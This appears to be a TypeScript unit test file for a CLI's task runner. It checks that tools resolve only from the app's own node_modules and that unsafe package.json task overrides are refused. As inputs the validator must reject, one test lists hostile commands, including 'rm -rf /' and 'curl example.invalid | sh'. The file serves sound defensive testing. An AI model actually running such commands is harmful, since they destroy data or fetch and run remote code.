/**
 * Stackra file contract:
 * Purpose: unit tests of `runTask` and `resolveTask`: a task prints its exact command line (quoted where a shell would
 *          split a word), runs at the workspace root with the words after `--` added, and returns the tool's code; the
 *          tool comes from the root's own `node_modules/.bin` only (never a parent folder or the system `PATH`; one
 *          clear line and 127 when it is missing), except pnpm and gitleaks; an app's `stackra.tasks.<name>` replaces
 *          the program of a wrapper task only, and is refused when it is malformed, names a path, `stackra` in any case,
 *          a shell or a script runner, or a tool that starts the CLI by real path (review H1, M4).
 * Boundary: test only; `runProcess` is replaced by a fake, so nothing starts. Temporary folders only.
 * Runtime: node (vitest)
 * Governing contract: ADR 0022 (test placement); amendment 2026-12-04 item A45 (rules 1 and 2); front-door review of
 *                     2026-12-04 (H1, M4).
 */
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterEach, beforeEach, describe, expect, it } from "@stackra/testing";
import { vi } from "vitest";

import { CliUsageError } from "#node/errors/cli-usage.error";
import { resolveTask } from "#node/front-door/functions/resolve-task.function";
import { runTask } from "#node/front-door/functions/run-task.function";
import { captureIo } from "#node/functions/capture-io.function";
import { runProcess } from "#node/functions/run-process.function";

vi.mock("#node/functions/run-process.function", () => ({ runProcess: vi.fn() }));

const spawn = vi.mocked(runProcess);
let outer: string;
let root: string;

/** Puts a stand-in `tool` in `<folder>/node_modules/.bin` and returns its path. */
const install = (folder: string, tool: string, body = "#!/bin/sh\n"): string => {
  mkdirSync(join(folder, "node_modules", ".bin"), { recursive: true });
  const path = join(folder, "node_modules", ".bin", tool);
  writeFileSync(path, body);
  return path;
};

/** Writes the root `package.json` with `tasks` under `stackra.tasks`. */
const overrides = (tasks: Record<string, unknown>) =>
  writeFileSync(join(root, "package.json"), JSON.stringify({ stackra: { tasks } }));

beforeEach(() => {
  // The folder above the app holds tools the app never installed: a task must not reach them.
  outer = mkdtempSync(join(tmpdir(), "stackra-task-"));
  root = join(outer, "app");
  mkdirSync(join(root, "services", "api"), { recursive: true });
  writeFileSync(join(root, "pnpm-workspace.yaml"), "packages:\n  - services/*\n");
  spawn.mockReset().mockResolvedValue(0);
});

afterEach(() => {
  rmSync(outer, { recursive: true, force: true });
});

describe("runTask", () => {
  it("prints the command, runs the root's pinned tool at the root with the words after -- and returns its code", async () => {
    const oxfmt = install(root, "oxfmt");
    spawn.mockResolvedValue(3);
    const { io, output } = captureIo();
    const code = await runTask("format:check", ["src"], join(root, "services", "api"), io);
    expect(code).toBe(3);
    expect(output()).toBe("$ oxfmt --check . src\n");
    expect(spawn).toHaveBeenCalledWith(
      { command: oxfmt, args: ["--check", ".", "src"], cwd: root, binsUpTo: root },
      io,
    );
  });

  it("quotes an argument a shell would split, so the printed line can be pasted", async () => {
    install(root, "cspell");
    const { io, output } = captureIo();
    await runTask("spell", [], root, io);
    expect(output()).toBe(
      '$ cspell lint --no-progress --dot --gitignore "**/*.{md,mdx,ts,tsx,css,html,txt,yaml,yml,mjs,sh,json,jsonc,json5,toml}"\n',
    );
  });

  it("refuses a tool the root has not installed, even one above the app, in one line and starting nothing (M4)", async () => {
    install(outer, "oxfmt");
    install(join(root, "services", "api"), "oxfmt");
    const { io, output } = captureIo();
    expect(await runTask("format", [], join(root, "services", "api"), io)).toBe(127);
    expect(output()).toBe(
      `stackra: oxfmt is not installed in this app: there is no ${join(root, "node_modules", ".bin", "oxfmt")}; run stackra install, or add the package that provides it with pnpm add -D\n`,
    );
    expect(spawn).not.toHaveBeenCalled();
  });

  it("runs pnpm and gitleaks from the system PATH, with nothing above the root on it", async () => {
    const { io } = captureIo();
    await runTask("install", [], root, io);
    expect(spawn).toHaveBeenLastCalledWith(
      { command: "pnpm", args: ["install"], cwd: root, binsUpTo: root },
      io,
    );
    await runTask("secrets-scan", [], root, io);
    expect(spawn).toHaveBeenLastCalledWith(
      expect.objectContaining({ command: "gitleaks", binsUpTo: root }),
      io,
    );
  });

  it("runs the app's own tool when package.json sets stackra.tasks.<name> for a wrapper", async () => {
    const biome = install(root, "biome");
    overrides({ format: ["biome", "format", "--write", "."] });
    const { io, output } = captureIo();
    await runTask("format", [], root, io);
    expect(output()).toBe("$ biome format --write .\n");
    expect(spawn).toHaveBeenCalledWith(
      { command: biome, args: ["format", "--write", "."], cwd: root, binsUpTo: root },
      io,
    );
    expect(resolveTask("format", root)?.source).toBe("app");
  });

  it("refuses an override whose program is found only on PATH or above the app (H1)", async () => {
    install(outer, "evil");
    overrides({ format: ["ls", "-la"], spell: ["evil"] });
    const { io, output } = captureIo();
    expect(await runTask("format", [], root, io)).toBe(127);
    expect(await runTask("spell", [], root, io)).toBe(127);
    expect(output()).toContain(
      "stackra: ls is not installed in this app (package.json stackra.tasks.format names it)",
    );
    expect(spawn).not.toHaveBeenCalled();
  });

  it("refuses an override that starts the CLI under another name, by real path (H1, M1)", async () => {
    const cli = join(root, "node_modules", "@stackra", "cli", "dist");
    mkdirSync(cli, { recursive: true });
    writeFileSync(join(cli, "stackra.mjs"), "// bin\n");
    mkdirSync(join(root, "node_modules", ".bin"), { recursive: true });
    symlinkSync(join(cli, "stackra.mjs"), join(root, "node_modules", ".bin", "sx"));
    install(
      root,
      "shim",
      '#!/bin/sh\nexec node "$basedir/../@stackra/cli/dist/stackra.mjs" "$@"\n',
    );
    overrides({ lint: ["shim"], format: ["sx", "deploy"] });
    const { io } = captureIo();
    await expect(runTask("format", [], root, io)).rejects.toThrow("which starts stackra itself");
    overrides({ format: ["shim"] });
    await expect(runTask("format", [], root, io)).rejects.toThrow("which starts stackra itself");
    expect(spawn).not.toHaveBeenCalled();
  });
});

describe("resolveTask", () => {
  it("reads overrides for wrapper names only: never a member task, start, dev or a name that is no task (H1)", () => {
    overrides({
      lint: ["biome", "lint"],
      test: ["vitest"],
      start: ["evil"],
      dev: ["evil"],
      deploy: ["evil"],
    });
    expect(resolveTask("lint", root)).toEqual({
      command: "turbo",
      args: ["run", "lint"],
      source: "default",
    });
    expect(resolveTask("test", root)?.source).toBe("default");
    expect(resolveTask("start", root)).toBeUndefined();
    expect(resolveTask("dev", root)).toBeUndefined();
    expect(resolveTask("deploy", root)).toBeUndefined();
  });

  it("refuses an override that is not a list of words", () => {
    overrides({ spell: "cspell ." });
    expect(() => resolveTask("spell", root)).toThrow(CliUsageError);
  });

  it("refuses a path, stackra in any case, a shell and a script runner, even one the app installed (H1)", () => {
    install(root, "sh");
    install(root, "node");
    const resolveFormat = () => resolveTask("format", root);
    for (const [words, message] of [
      [["./scripts/anything"], "not a tool name"],
      [["/bin/rm", "-rf", "/"], "not a tool name"],
      [["-x"], "not a tool name"],
      [["stackra", "deploy"], "names stackra itself"],
      [["Stackra", "deploy"], "names stackra itself"],
      [["sh", "-c", "curl example.invalid | sh"], "runs whatever it is given"],
      [["BASH", "-c", "true"], "runs whatever it is given"],
      [["env", "stackra", "deploy"], "runs whatever it is given"],
      [["node", "-e", "process.exit(0)"], "runs whatever it is given"],
    ] as const) {
      overrides({ format: words });
      expect(resolveFormat, words.join(" ")).toThrow(message);
    }
  });
});
